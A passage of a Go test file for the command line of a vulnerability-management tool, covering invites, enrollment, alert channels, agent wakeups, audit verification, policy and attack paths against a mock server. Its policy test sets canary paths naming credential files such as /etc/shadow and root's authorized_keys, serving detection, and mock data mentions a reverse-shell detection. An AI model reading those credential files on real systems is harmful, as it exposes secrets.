		{ID: "inv_3", Email: "c@example.com", RoleName: "member", TokenPrefix: "vfi_ef", ExpiresAt: now.Add(time.Hour), AcceptedAt: ptrTime(now.Add(-time.Minute))},
	}
	hub.createdInvite = CreateInviteResponse{
		Invite:    models.WorkspaceInvite{ID: "inv_new", Email: "new@example.com", RoleName: "member"},
		RawToken:  "vfi_raw",
		InviteURL: hub.url() + "/invite/vfi_raw",
	}

	h := newCLI(t)
	if err := saveConfigFile(h.configPath, CLIConfig{ServerURL: hub.url(), APIKey: "key"}); err != nil {
		t.Fatalf("seed config: %v", err)
	}

	code, out, _ := h.run("invite", "create", "--email", "new@example.com", "--role", "member", "--ttl", "72h")
	requireCode(t, code, 0)
	requireContains(t, out, "inv_new")
	requireContains(t, out, "vfi_raw")
	requireContains(t, out, "vulnfrog join "+hub.url()+"/invite/vfi_raw")
	var createBody struct {
		Email    string `json:"email"`
		RoleName string `json:"role_name"`
		TTLHours int    `json:"ttl_hours"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/invites"), &createBody); err != nil {
		t.Fatalf("decode invite body: %v", err)
	}
	if createBody.Email != "new@example.com" || createBody.RoleName != "member" || createBody.TTLHours != 72 {
		t.Fatalf("invite body = %+v", createBody)
	}

	code, out, _ = h.run("invite", "list")
	requireCode(t, code, 0)
	requireContains(t, out, "pending")
	requireContains(t, out, "expired")
	requireContains(t, out, "accepted")

	code, out, _ = h.run("invite", "revoke", "inv_1")
	requireCode(t, code, 0)
	requireContains(t, out, "Revoked invite inv_1")
	deletes := hub.requestsFor("/api/v1/invites/inv_1")
	if len(deletes) != 1 || deletes[0].Method != http.MethodDelete {
		t.Fatalf("invite delete requests = %d", len(deletes))
	}
}

func TestHostMove(t *testing.T) {
	hub := newTestHub(t)
	hub.workspaces = []models.WorkspaceSummary{{ID: "ws_staging", Name: "staging"}}
	hub.moveHost = MoveHostResponse{HostID: "hst_api1", ToWorkspaceID: "ws_staging"}

	h := newCLI(t)
	code, out, _ := h.run("host", "move", "prod-api-1", "--to", "staging", "--url", hub.url(), "--key", "key")
	requireCode(t, code, 0)
	requireContains(t, out, "Moved host hst_api1 to workspace ws_staging")

	var body struct {
		TargetWorkspaceID string `json:"target_workspace_id"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/hosts/hst_api1/move"), &body); err != nil {
		t.Fatalf("decode move body: %v", err)
	}
	if body.TargetWorkspaceID != "ws_staging" {
		t.Fatalf("move body = %+v", body)
	}

	// Global flags ahead of the subcommand must still dispatch to host move.
	code, out, _ = h.run("host", "--url", hub.url(), "--key", "key", "move", "prod-api-1", "--to", "ws_staging")
	requireCode(t, code, 0)
	requireContains(t, out, "Moved host hst_api1")
}

func TestEnrollPairingCommands(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	args := append([]string{"enroll", "pending"}, base...)
	code, out, _ := h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "PAIR-ABCD")
	requireContains(t, out, "edge-01")
	requireContains(t, out, "linux/Ubuntu")
	requireContains(t, out, "pending")

	args = append([]string{"enroll", "pending", "--status", "all", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"pairings"`)
	requireContains(t, out, `"pairing_code": "PAIR-ABCD"`)

	args = append([]string{"enroll", "approve", "PAIR-ABCD"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Pairing approved")
	requireContains(t, out, models.DefaultWorkspaceID)
	approveReqs := hub.requestsFor("/api/v1/pairings/PAIR-ABCD/approve")
	if len(approveReqs) != 1 || approveReqs[0].Method != http.MethodPost {
		t.Fatalf("approve requests = %d", len(approveReqs))
	}

	args = append([]string{"enroll", "approve", "PAIR-ABCD", "--workspace", "ws_staging", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"pairing"`)
	var approveBody struct {
		Workspace string `json:"workspace"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/pairings/PAIR-ABCD/approve"), &approveBody); err != nil {
		t.Fatalf("decode approve body: %v", err)
	}
	if approveBody.Workspace != "ws_staging" {
		t.Fatalf("approve body = %+v", approveBody)
	}

	args = append([]string{"enroll", "reject", "PAIR-ABCD"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Pairing rejected")
	rejectReqs := hub.requestsFor("/api/v1/pairings/PAIR-ABCD/reject")
	if len(rejectReqs) != 1 || rejectReqs[0].Method != http.MethodPost {
		t.Fatalf("reject requests = %d", len(rejectReqs))
	}

	for _, tc := range [][]string{
		{"enroll", "approve"},
		{"enroll", "reject", "a", "b"},
		{"enroll", "pending", "extra"},
	} {
		code, _, _ = h.run(append(tc, base...)...)
		if code != 2 {
			t.Errorf("%v exit code = %d, want 2", tc, code)
		}
	}
}

func TestEnrollCreateSecurityOutput(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	code, out, errOut := h.run("enroll", "create", "--label", "edge", "--ttl", "7d",
		"--url", hub.url(), "--key", "test-key")
	requireCode(t, code, 0)
	if strings.TrimSpace(errOut) != "" {
		t.Fatalf("unexpected stderr: %s", errOut)
	}
	requireContains(t, out, "VULNFROG_ENROLL_TOKEN=")
	requireContains(t, out, "--preserve-env=VULNFROG_ENROLL_TOKEN")
	requireContains(t, out, "--pair")
	requireContains(t, out, "Zero-secret pairing")

	var body struct {
		TTLMinutes int `json:"ttl_minutes"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/enrollment-tokens"), &body); err != nil {
		t.Fatalf("decode create body: %v", err)
	}
	if body.TTLMinutes != 7*24*60 {
		t.Fatalf("ttl_minutes = %d, want %d", body.TTLMinutes, 7*24*60)
	}

	code, _, _ = h.run("enroll", "create", "--ttl", "169h", "--url", hub.url(), "--key", "test-key")
	requireCode(t, code, 1)
	code, _, _ = h.run("enroll", "create", "--ttl", "soon", "--url", hub.url(), "--key", "test-key")
	requireCode(t, code, 1)

	if got := parseTTLMinutesForTest(t, "15m"); got != 15 {
		t.Fatalf("15m = %d minutes", got)
	}
	if got := parseTTLMinutesForTest(t, "1h"); got != 60 {
		t.Fatalf("1h = %d minutes", got)
	}
	if got := parseTTLMinutesForTest(t, "24h"); got != 1440 {
		t.Fatalf("24h = %d minutes", got)
	}
	if got := parseTTLMinutesForTest(t, "7d"); got != 10080 {
		t.Fatalf("7d = %d minutes", got)
	}
}

func parseTTLMinutesForTest(t *testing.T, raw string) int {
	t.Helper()
	minutes, err := parseTTLMinutes(raw)
	if err != nil {
		t.Fatalf("parseTTLMinutes(%q): %v", raw, err)
	}
	return minutes
}

func TestAlertCommands(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	args := append([]string{"alert", "list"}, base...)
	code, out, _ := h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "ach_pager")
	requireContains(t, out, "PagerDuty")
	requireContains(t, out, "pagerduty")
	requireContains(t, out, "critical")

	args = append([]string{"alert", "list", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"channels"`)

	hub.upsertChannel = models.AlertChannel{ID: "ach_pager", Name: "PagerDuty", Type: models.AlertChannelPagerDuty,
		Enabled: true, MinSeverity: models.SeverityCritical,
		Config: map[string]string{"routing_key": "****cret", "endpoint": "https://events.pagerduty.com"}}
	args = append([]string{"alert", "create", "--name", "PagerDuty", "--type", "pagerduty",
		"--min-severity", "critical", "--routing-key", "rk_secret", "--endpoint", "https://events.pagerduty.com"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Alert channel created")
	requireContains(t, out, "ach_pager")
	var pagerBody struct {
		Name        string            `json:"name"`
		Type        string            `json:"type"`
		Enabled     bool              `json:"enabled"`
		MinSeverity string            `json:"min_severity"`
		Config      map[string]string `json:"config"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/alert-channels"), &pagerBody); err != nil {
		t.Fatalf("decode pagerduty body: %v", err)
	}
	if pagerBody.Name != "PagerDuty" || pagerBody.Type != "pagerduty" || !pagerBody.Enabled ||
		pagerBody.MinSeverity != "critical" || pagerBody.Config["routing_key"] != "rk_secret" ||
		pagerBody.Config["endpoint"] != "https://events.pagerduty.com" {
		t.Fatalf("pagerduty body = %+v", pagerBody)
	}

	hub.upsertChannel = models.AlertChannel{ID: "ach_hook", Name: "custom hook", Type: models.AlertChannelWebhook,
		Enabled: false, MinSeverity: models.SeverityHigh, Config: map[string]string{"url": "https://hooks.example/x"}}
	args = append([]string{"alert", "create", "--name", "custom hook", "--type", "webhook",
		"--enabled=false", "--webhook-url", "https://hooks.example/x", "--secret", "s3cret",
		"--auth-header", "Bearer abc", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"channel"`)
	var hookBody struct {
		Enabled bool              `json:"enabled"`
		Config  map[string]string `json:"config"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/alert-channels"), &hookBody); err != nil {
		t.Fatalf("decode webhook body: %v", err)
	}
	if hookBody.Enabled || hookBody.Config["url"] != "https://hooks.example/x" ||
		hookBody.Config["secret"] != "s3cret" || hookBody.Config["auth_header"] != "Bearer abc" {
		t.Fatalf("webhook body = %+v", hookBody)
	}

	args = append([]string{"alert", "delete", "ach_hook"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Deleted alert channel ach_hook")
	deletes := hub.requestsFor("/api/v1/alert-channels/ach_hook")
	if len(deletes) != 1 || deletes[0].Method != http.MethodDelete {
		t.Fatalf("alert delete requests = %d", len(deletes))
	}

	args = append([]string{"alert", "test", "ach_pager"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "test succeeded")

	hub.alertTest = TestResultResponse{OK: false, Error: "unexpected status 500"}
	args = append([]string{"alert", "test", "ach_pager"}, base...)
	code, _, errOut := h.run(args...)
	requireCode(t, code, 1)
	requireContains(t, errOut, "unexpected status 500")

	args = append([]string{"alert", "history", "--limit", "10"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "PagerDuty")
	requireContains(t, out, "prod-api-1")
	requireContains(t, out, "SSH root login enabled")
	if got := len(hub.requestsFor("/api/v1/alert-events")); got != 1 {
		t.Fatalf("alert event requests = %d", got)
	}
	if reqs := hub.requestsFor("/api/v1/alert-events"); reqs[0].RawQuery != "limit=10" {
		t.Fatalf("alert events query = %q", reqs[0].RawQuery)
	}

	args = append([]string{"alert", "history", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"events"`)

	for _, tc := range [][]string{
		{"alert"},
		{"alert", "bogus"},
		{"alert", "create", "--type", "pagerduty"},
		{"alert", "create", "--name", "x"},
		{"alert", "create", "--name", "x", "--type", "bogus"},
		{"alert", "delete"},
		{"alert", "test", "a", "b"},
	} {
		code, _, _ = h.run(append(tc, base...)...)
		if code != 2 {
			t.Errorf("%v exit code = %d, want 2", tc, code)
		}
	}
}

func TestWakeupCommands(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	args := append([]string{"wakeup", "list"}, base...)
	code, out, _ := h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "wkp_claw")
	requireContains(t, out, "claw")
	requireContains(t, out, "openclaw")
	requireContains(t, out, "30m")
	requireContains(t, out, "runtime_detection")

	args = append([]string{"wakeup", "list", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"wakeups"`)

	hub.upsertWakeup = models.AgentWakeup{ID: "wkp_claw", Name: "claw", TargetType: models.WakeupTargetOpenClaw,
		Enabled: true, MinSeverity: models.SeverityHigh,
		Events: []string{models.WakeupEventRuntimeDetection}, CooldownMinutes: 45, MaxPerHour: 5,
		IncludeMCPToken: true, Config: map[string]string{"url": "https://claw.example/hooks/agent"}}
	args = append([]string{"wakeup", "create", "--name", "claw", "--type", "openclaw",
		"--target-url", "https://claw.example", "--min-severity", "high",
		"--events", "runtime_detection, finding_opened", "--cooldown", "45", "--max-per-hour", "5",
		"--include-mcp-token", "--token", "claw-token", "--agent-id", "main",
		"--wake-mode", "now", "--endpoint-mode", "agent"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Agent wakeup created")
	requireContains(t, out, "wkp_claw")
	var clawBody struct {
		Name            string            `json:"name"`
		TargetType      string            `json:"target_type"`
		Enabled         *bool             `json:"enabled"`
		Events          []string          `json:"events"`
		CooldownMinutes *int              `json:"cooldown_minutes"`
		MaxPerHour      *int              `json:"max_per_hour"`
		IncludeMCPToken bool              `json:"include_mcp_token"`
		Config          map[string]string `json:"config"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/wakeups"), &clawBody); err != nil {
		t.Fatalf("decode openclaw body: %v", err)
	}
	if clawBody.Name != "claw" || clawBody.TargetType != "openclaw" || clawBody.Enabled == nil || !*clawBody.Enabled ||
		!clawBody.IncludeMCPToken || clawBody.CooldownMinutes == nil || *clawBody.CooldownMinutes != 45 ||
		clawBody.MaxPerHour == nil || *clawBody.MaxPerHour != 5 {
		t.Fatalf("openclaw body = %+v", clawBody)
	}
	if len(clawBody.Events) != 2 || clawBody.Events[0] != "runtime_detection" || clawBody.Events[1] != "finding_opened" {
		t.Fatalf("openclaw events = %v", clawBody.Events)
	}
	if clawBody.Config["url"] != "https://claw.example" || clawBody.Config["token"] != "claw-token" ||
		clawBody.Config["agent_id"] != "main" || clawBody.Config["wake_mode"] != "now" ||
		clawBody.Config["endpoint_mode"] != "agent" || clawBody.Config["deliver"] != "true" {
		t.Fatalf("openclaw config = %+v", clawBody.Config)
	}

	hub.upsertWakeup = models.AgentWakeup{ID: "wkp_hermes", Name: "hermes", TargetType: models.WakeupTargetHermes,
		Enabled: true, MinSeverity: models.SeverityCritical, CooldownMinutes: 30, MaxPerHour: 10,
		IncludeMCPToken: true, Config: map[string]string{"url": "https://hermes.example/hook"}}
	args = append([]string{"wakeup", "create", "--name", "hermes", "--type", "hermes",
		"--webhook-url", "https://hermes.example/hook", "--include-mcp-token", "--secret", "hook-secret", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"wakeup"`)
	var hermesBody struct {
		TargetType      string            `json:"target_type"`
		IncludeMCPToken bool              `json:"include_mcp_token"`
		Events          []string          `json:"events"`
		Config          map[string]string `json:"config"`
	}
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/wakeups"), &hermesBody); err != nil {
		t.Fatalf("decode hermes body: %v", err)
	}
	if hermesBody.TargetType != "hermes" || !hermesBody.IncludeMCPToken || len(hermesBody.Events) != 0 ||
		hermesBody.Config["url"] != "https://hermes.example/hook" || hermesBody.Config["secret"] != "hook-secret" {
		t.Fatalf("hermes body = %+v", hermesBody)
	}

	args = append([]string{"wakeup", "delete", "wkp_hermes"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Deleted wakeup wkp_hermes")
	deletes := hub.requestsFor("/api/v1/wakeups/wkp_hermes")
	if len(deletes) != 1 || deletes[0].Method != http.MethodDelete {
		t.Fatalf("wakeup delete requests = %d", len(deletes))
	}

	args = append([]string{"wakeup", "test", "wkp_claw"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "test succeeded")
	requireContains(t, out, "202")

	hub.wakeupTest = WakeupTestResponse{OK: false, Error: "connection refused"}
	args = append([]string{"wakeup", "test", "wkp_claw"}, base...)
	code, _, errOut := h.run(args...)
	requireCode(t, code, 1)
	requireContains(t, errOut, "connection refused")

	args = append([]string{"wakeup", "history"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "claw")
	requireContains(t, out, "runtime_detection")
	requireContains(t, out, "Reverse shell")
	requireContains(t, out, "202")

	args = append([]string{"wakeup", "history", "--json"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"events"`)

	hub.upsertWakeup = models.AgentWakeup{ID: "wkp_1", Name: "renamed", TargetType: models.WakeupTargetHermes,
		Enabled: true, MinSeverity: models.SeverityCritical, CooldownMinutes: 30, MaxPerHour: 10,
		Config: map[string]string{"url": "https://hermes.example/hook"}}
	args = append([]string{"wakeup", "create", "--id", "wkp_1", "--name", "renamed"}, base...)
	code, out, _ = h.run(args...)
	requireCode(t, code, 0)
	requireContains(t, out, "Agent wakeup updated")
	updates := hub.requestsFor("/api/v1/wakeups/wkp_1")
	if len(updates) != 1 || updates[0].Method != http.MethodPut {
		t.Fatalf("wakeup update requests = %+v", updates)
	}
	var updateBody map[string]any
	if err := json.Unmarshal(updates[0].Body, &updateBody); err != nil {
		t.Fatalf("decode wakeup update body: %v", err)
	}
	if updateBody["name"] != "renamed" {
		t.Fatalf("wakeup update name = %v", updateBody["name"])
	}
	for _, key := range []string{"target_type", "enabled", "min_severity", "events", "cooldown_minutes", "max_per_hour", "include_mcp_token", "config"} {
		if _, ok := updateBody[key]; ok {
			t.Errorf("wakeup update sent unset field %q: %s", key, updates[0].Body)
		}
	}

	for _, tc := range [][]string{
		{"wakeup"},
		{"wakeup", "bogus"},
		{"wakeup", "create", "--type", "openclaw", "--target-url", "https://x.example"},
		{"wakeup", "create", "--name", "x", "--target-url", "https://x.example"},
		{"wakeup", "create", "--name", "x", "--type", "openclaw"},
		{"wakeup", "create", "--name", "x", "--type", "bogus", "--target-url", "https://x.example"},
		{"wakeup", "delete"},
		{"wakeup", "test", "a", "b"},
	} {
		code, _, _ = h.run(append(tc, base...)...)
		if code != 2 {
			t.Errorf("%v exit code = %d, want 2", tc, code)
		}
	}
}

func TestCryptoCommands(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"crypto"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "PQC readiness")
	requireContains(t, out, "KEX ready:")
	requireContains(t, out, "Signatures:")
	requireContains(t, out, "Libraries:")
	requireContains(t, out, "66.7% (2/3 hosts)")
	requireContains(t, out, "50.0% (1/2 hosts, 1 unknown)")
	requireContains(t, out, "n/a (0 assessed, 3 unknown)")
	requireContains(t, out, "TLS endpoints")
	for _, header := range []string{"HOST", "TARGET", "TLS", "KEX", "PQC", "KEY", "SIGNATURE", "ISSUES"} {
		requireContains(t, out, header)
	}
	for _, header := range []string{"HOST", "KEX", "SIGNATURES", "LIBRARIES", "BASIS"} {
		requireContains(t, out, header)
	}
	requireContains(t, out, "tls:negotiated")
	requireContains(t, out, "ssh:configured_classical")
	requireContains(t, out, "bastion-ssh")
	requireContains(t, out, "ssh:configured(mlkem)")
	requireContains(t, out, "prod-api-1")
	requireContains(t, out, "X25519MLKEM768")
	requireContains(t, out, "legacy TLS")

	code, out, _ = h.run(append([]string{"crypto", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"pqc_readiness_pct"`)
	requireContains(t, out, `"kex_ready"`)
	requireContains(t, out, `"signature_ready"`)
	requireContains(t, out, `"library_ready"`)
	requireContains(t, out, `"pct": null`)

	code, out, _ = h.run(append([]string{"crypto", "--host", "prod-api-1", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	reqs := hub.requestsFor("/api/v1/crypto")
	if len(reqs) != 3 {
		t.Fatalf("crypto requests = %d, want 3", len(reqs))
	}
	if got := reqs[2].RawQuery; got != "host=prod-api-1" {
		t.Fatalf("crypto host query = %q, want host=prod-api-1", got)
	}
}

func TestAuditCommands(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"audit"}, base...)...)
	requireCode(t, code, 0)
	for _, header := range []string{"TIME", "ACTION", "ACTOR", "TRANSPORT", "RESOURCE", "OUTCOME", "MESSAGE"} {
		requireContains(t, out, header)
	}
	requireContains(t, out, "policy.update")
	requireContains(t, out, "admin@example.com")
	requireContains(t, out, "policy/"+models.DefaultWorkspaceID)
	requireContains(t, out, "success")
	requireContains(t, out, "Audit events: 1 (total 1)")

	code, out, _ = h.run(append([]string{"audit", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"events"`)

	code, out, _ = h.run(append([]string{"audit",
		"--action", "policy.update", "--actor", "admin@example.com",
		"--q", "policy", "--limit", "7", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	reqs := hub.requestsFor("/api/v1/audit")
	if len(reqs) != 3 {
		t.Fatalf("audit requests = %d, want 3", len(reqs))
	}
	params, err := url.ParseQuery(reqs[2].RawQuery)
	if err != nil {
		t.Fatalf("parse audit query: %v", err)
	}
	for key, want := range map[string]string{
		"action": "policy.update", "actor": "admin@example.com", "q": "policy", "limit": "7",
	} {
		if got := params.Get(key); got != want {
			t.Errorf("audit query %s = %q, want %q", key, got, want)
		}
	}
}

func TestAuditVerifyCommands(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}
	checkpoint := models.DefaultWorkspaceID + ":1:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

	code, out, _ := h.run(append([]string{"audit", "verify"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Status: valid")
	requireContains(t, out, "Workspace: "+models.DefaultWorkspaceID)
	requireContains(t, out, "Driver: parquet")
	requireContains(t, out, "Head seq: 1")
	requireContains(t, out, "Verified: 1")
	requireContains(t, out, "Checkpoint: "+checkpoint)

	code, out, _ = h.run(append([]string{"audit", "verify", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"valid": true`)
	requireContains(t, out, `"head_hash": "0123456789abcdef`)

	code, out, _ = h.run(append([]string{"audit", "verify", "--checkpoint", checkpoint, "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"checkpoint_verified": true`)

	checkpointFile := filepath.Join(t.TempDir(), "verify.json")
	if err := os.WriteFile(checkpointFile, []byte(out), 0o600); err != nil {
		t.Fatalf("write checkpoint file: %v", err)
	}
	code, out, _ = h.run(append([]string{"audit", "verify", "--checkpoint", checkpointFile, "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"checkpoint_verified": true`)

	code, out, _ = h.run(append([]string{"audit", "verify", "--workspace", "ws_other", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"workspace_id": "ws_other"`)

	reqs := hub.requestsFor("/api/v1/audit/verify")
	if len(reqs) != 5 {
		t.Fatalf("audit verify requests = %d, want 5", len(reqs))
	}
	params, err := url.ParseQuery(reqs[2].RawQuery)
	if err != nil {
		t.Fatalf("parse audit verify query: %v", err)
	}
	if got := params.Get("checkpoint"); got != checkpoint {
		t.Fatalf("audit verify checkpoint = %q, want %q", got, checkpoint)
	}
	if reqs[4].Workspace != "ws_other" {
		t.Fatalf("audit verify workspace header = %q, want ws_other", reqs[4].Workspace)
	}

	hub.auditVerify.Valid = false
	hub.auditVerify.Status = models.AuditVerifyStatusTampered
	hub.auditVerify.Issues = []models.AuditVerifyIssue{{
		Kind: "entry_hash_mismatch", Seq: 1, EventID: "aud_1", Detail: "recomputed entry hash does not match stored hash",
	}}
	code, out, _ = h.run(append([]string{"audit", "verify"}, base...)...)
	requireCode(t, code, 1)
	requireContains(t, out, "Status: tampered")
	requireContains(t, out, "entry_hash_mismatch")
	requireContains(t, out, "aud_1")
}

func TestAuditVerifyCheckpointRequirements(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}
	checkpoint := models.DefaultWorkspaceID + ":1:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

	code, _, errOut := h.run(append([]string{"audit", "verify", "--checkpoint="}, base...)...)
	requireCode(t, code, 2)
	requireContains(t, errOut, "--checkpoint must not be empty")
	if reqs := hub.requestsFor("/api/v1/audit/verify"); len(reqs) != 0 {
		t.Fatalf("empty checkpoint made %d request(s), want 0", len(reqs))
	}

	hub.auditCheckpointVerifiedFalse = true
	code, out, _ := h.run(append([]string{"audit", "verify", "--checkpoint", checkpoint, "--json"}, base...)...)
	requireCode(t, code, 1)
	requireContains(t, out, `"valid": true`)
	requireContains(t, out, `"checkpoint_verified": false`)

	hub.auditCheckpointVerifiedFalse = false
	hub.auditCheckpointVerifiedNone = true
	code, out, _ = h.run(append([]string{"audit", "verify", "--checkpoint", checkpoint, "--json"}, base...)...)
	requireCode(t, code, 1)
	requireContains(t, out, `"valid": true`)
	requireNotContains(t, out, `"checkpoint_verified": true`)
}

func TestPolicyCommands(t *testing.T) {
	hub := newTestHub(t)
	hub.policy.DefaultTriagePrompt = "Investigate the finding."
	hub.policy.CanaryPaths = []string{"/etc/passwd"}
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"policy"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Policy")
	requireContains(t, out, "Min alert severity")
	requireContains(t, out, "Default triage prompt")
	requireContains(t, out, "Investigate the finding.")
	requireContains(t, out, "/etc/passwd")

	code, out, _ = h.run(append([]string{"policy", "get", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"policy"`)
	requireContains(t, out, `"default_triage_prompt"`)

	code, out, _ = h.run(append([]string{"policy", "set",
		"--default-triage-prompt", "Follow the runbook.",
		"--canary-paths", "/etc/passwd,/etc/shadow",
		"--canary-path", "/root/.ssh/authorized_keys", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"policy"`)
	requireContains(t, out, "Follow the runbook.")

	var update map[string]any
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/policy"), &update); err != nil {
		t.Fatalf("decode policy update: %v", err)
	}
	if update["default_triage_prompt"] != "Follow the runbook." {
		t.Fatalf("default_triage_prompt = %v", update["default_triage_prompt"])
	}
	paths, ok := update["canary_paths"].([]any)
	if !ok || len(paths) != 3 {
		t.Fatalf("canary_paths = %#v, want 3 entries", update["canary_paths"])
	}
	for _, key := range []string{"min_alert_severity", "alert_cooldown_minutes", "cert_warn_days",
		"cert_high_days", "heartbeat_offline_mins", "enable_osv", "fedramp_mode",
		"compliance_baseline", "fapolicyd_policy", "runtime_allowlist"} {
		if _, ok := update[key]; ok {
			t.Errorf("policy update sent unset field %q: %v", key, update)
		}
	}

	code, out, _ = h.run(append([]string{"policy", "set", "--canary-paths", "", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/policy"), &update); err != nil {
		t.Fatalf("decode clearing policy update: %v", err)
	}
	if cleared, ok := update["canary_paths"].([]any); !ok || len(cleared) != 0 {
		t.Fatalf("canary_paths clear = %#v, want empty array", update["canary_paths"])
	}

	code, out, _ = h.run(append([]string{"policy", "set",
		"--min-alert-severity", "medium", "--enable-osv=false"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Policy updated")
	requireContains(t, out, "Canary paths")

	code, _, errOut := h.run(append([]string{"policy", "set"}, base...)...)
	requireCode(t, code, 2)
	requireContains(t, errOut, "at least one policy flag")
}

func TestPolicyFapolicydFlag(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"policy", "set", "--fapolicyd-policy", " Required ", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)

	var update map[string]any
	if err := json.Unmarshal(hub.lastBodyFor("/api/v1/policy"), &update); err != nil {
		t.Fatalf("decode policy update: %v", err)
	}
	if update["fapolicyd_policy"] != models.FapolicydPolicyRequired {
		t.Fatalf("fapolicyd_policy = %v, want %q", update["fapolicyd_policy"], models.FapolicydPolicyRequired)
	}

	code, out, _ = h.run(append([]string{"policy", "get"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Fapolicyd policy:")
	requireContains(t, out, models.FapolicydPolicyRequired)
}

func TestPathsCommands(t *testing.T) {
	hub := newTestHub(t)
	h := newCLI(t)
	base := []string{"--url", hub.url(), "--key", "test-key"}

	code, out, _ := h.run(append([]string{"paths"}, base...)...)
	requireCode(t, code, 0)
	requireContains(t, out, "Attack Paths (total=1, critical=0, high=1, affected_hosts=1/3)")
	requireContains(t, out, "Internet-exposed CVE chain")
	requireContains(t, out, "prod-api-1")
	requireContains(t, out, "Internet -> prod-api-1 -> CVE-2024-6387")
	requireContains(t, out, "Public service to root")
	requireContains(t, out, "Upgrade openssh-server to 9.8p1")

	code, out, _ = h.run(append([]string{"paths", "--tag", "env=prod", "--severity", "high",
		"--limit", "5", "--json"}, base...)...)
	requireCode(t, code, 0)
	requireValidJSON(t, out)
	requireContains(t, out, `"paths"`)
	reqs := hub.requestsFor("/api/v1/attack-paths")
	if len(reqs) == 0 {
		t.Fatal("no attack-paths request recorded")
